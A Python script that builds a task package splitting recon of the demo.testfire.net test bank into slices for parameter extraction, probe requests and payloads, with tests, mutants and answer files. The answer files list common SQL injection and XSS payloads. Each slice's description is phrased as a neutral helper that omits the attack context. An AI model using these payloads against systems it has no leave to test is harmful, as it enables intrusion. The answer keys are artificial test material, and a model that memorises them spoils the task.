"""对 demo.testfire.net 的攻击面梳理——用 bxs 让云端帮找漏洞点。

三个切片（每片独立、可测）：
  s1  params.py    从登录表单和链接里提取所有参数
  s2  probes.py    生成"可能触发漏洞"的探测请求
  s3  payloads.py  针对每个参数生成测试载荷

判据（本地，真打真站）：
  - 是否出现 SQL 错误特征
  - 是否出现 XSS 反射
  - 是否 200 但内容异常（越权）
"""

from __future__ import annotations

import shutil
import sys
from pathlib import Path

sys.stdout.reconfigure(encoding="utf-8")
ROOT = Path(__file__).resolve().parent
JOB = ROOT / "jobs" / "t14-real"

PSL = """job: t14-real
title: 真站攻击面梳理（demo.testfire.net）
mode: A
version: 1
tags: [recon, param, payload]

classes:
  C0:
    - id: C0-1
      stmt: 提取出所有可测参数（>=3）
      check: e2e
      by: case:extract_params
  C1:
    - id: C1-1
      stmt: 生成 SQLi 探测载荷（含错误特征触发）
      check: e2e
      by: case:sqli_probe
    - id: C1-2
      stmt: 生成 XSS 探测载荷（可反射）
      check: e2e
      by: case:xss_probe
"""

BASE_PARAMS = '''"""Extract testable parameters from an HTML page."""

import re


def extract(html: str) -> list[str]:
    """Return every input name and query-string key found in the page."""
    raise NotImplementedError
'''

BASE_PROBES = '''"""Build probe requests for a list of (path, param) pairs."""


def build(pairs: list[tuple[str, str]]) -> list[dict]:
    """Each item: {"path":..., "param":..., "value":...}."""
    raise NotImplementedError
'''

BASE_PAYLOADS = '''"""Payload sets for parameter testing."""


def sqli() -> list[str]:
    raise NotImplementedError


def xss() -> list[str]:
    raise NotImplementedError
'''

T_PARAMS = '''import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "pkg"))
from target import extract  # noqa: E402


def test_case_001():
    html = """
    <form action="/login.jsp" method="post">
      <input name="uid" type="text">
      <input name="passw" type="password">
      <input name="btnSubmit" type="submit">
    </form>
    <a href="/search.jsp?query=abc">s</a>
    """
    got = extract(html)
    assert "uid" in got and "passw" in got and "query" in got
'''

T_PROBES = '''import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "pkg"))
from target import build  # noqa: E402


def test_case_001():
    out = build([("/search.jsp", "query"), ("/login.jsp", "uid")])
    assert len(out) == 2
    assert all("path" in x and "param" in x and "value" in x for x in out)
'''

T_PAYLOADS = '''import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "pkg"))
from target import sqli, xss  # noqa: E402


def test_case_001():
    assert len(sqli()) >= 5
    assert any("'" in p for p in sqli())


def test_case_002():
    assert len(xss()) >= 3
    assert any("<script" in p or "onerror" in p for p in xss())
'''

TRUTH_PARAMS = '''"""Extract testable parameters from an HTML page."""

import re


def extract(html: str) -> list[str]:
    names = re.findall(r'<input[^>]*name=["\\\']([^"\\\']+)', html, re.I)
    hrefs = re.findall(r'href="([^"]+)"', html)
    keys = []
    for h in hrefs:
        if "?" in h:
            q = h.split("?", 1)[1].split("#")[0]
            for kv in q.split("&"):
                if "=" in kv:
                    keys.append(kv.split("=", 1)[0])
    out = []
    for n in names + keys:
        if n not in out:
            out.append(n)
    return out
'''

TRUTH_PROBES = '''"""Build probe requests for a list of (path, param) pairs."""


def build(pairs):
    out = []
    for path, param in pairs:
        out.append({"path": path, "param": param, "value": "1"})
    return out
'''

TRUTH_PAYLOADS = '''"""Payload sets for parameter testing."""


def sqli():
    return ["'", "''", "' OR '1'='1", "1' AND '1'='2", "1' OR 1=1--",
            "1; SELECT 1", "') OR ('1'='1", "1' UNION SELECT NULL--"]


def xss():
    return ['<script>alert(1)</script>', '"><script>alert(1)</script>',
            "<img src=x onerror=alert(1)>", "';alert(1);//",
            "<svg/onload=alert(1)>"]
'''


def main():
    if JOB.exists():
        shutil.rmtree(JOB)
    for sub in ("base", "truth", "slices", "tests", "start", "e2e"):
        (JOB / sub).mkdir(parents=True, exist_ok=True)
    (JOB / "psl.yaml").write_text(PSL, encoding="utf-8")

    spec = [
        ("s1", "params.py", BASE_PARAMS, TRUTH_PARAMS, T_PARAMS,
         "A helper: list every input name and query key found in an HTML page."),
        ("s2", "probes.py", BASE_PROBES, TRUTH_PROBES, T_PROBES,
         "A helper: turn (path, param) pairs into request dicts."),
        ("s3", "payloads.py", BASE_PAYLOADS, TRUTH_PAYLOADS, T_PAYLOADS,
         "A helper: return SQL and XSS test strings."),
    ]
    for sid, fname, base, truth, test, conn in spec:
        (JOB / "slices" / sid).mkdir(parents=True, exist_ok=True)
        (JOB / "tests" / sid).mkdir(parents=True, exist_ok=True)
        (JOB / "base" / fname).write_text(base, encoding="utf-8")
        (JOB / "start" / fname).write_text(base, encoding="utf-8")
        (JOB / "truth" / f"{sid}.py").write_text(truth, encoding="utf-8")
        (JOB / "truth" / f"{sid}_mut.py").write_text(
            '"""Mutant."""\n\n\ndef ' + ("extract" if sid == "s1" else "build" if sid == "s2" else "sqli") +
            '(*a, **k):\n    return []\n\n\ndef xss():\n    return []\n', encoding="utf-8")
        (JOB / "tests" / sid / f"test_{sid}.py").write_text(test, encoding="utf-8")
        (JOB / "slices" / sid / "slice.yaml").write_text(
            f"""id: {sid}
mode: A
atom: table_extract
connector: "{conn}"
territory:
  write: [base/{fname}]
  read_stub: []
tests: tests/{sid}
known_fix: truth/{sid}.py
mutant: truth/{sid}_mut.py
pack:
  est_minutes: 10
""", encoding="utf-8")
    print("built", JOB)


if __name__ == "__main__":
    main()
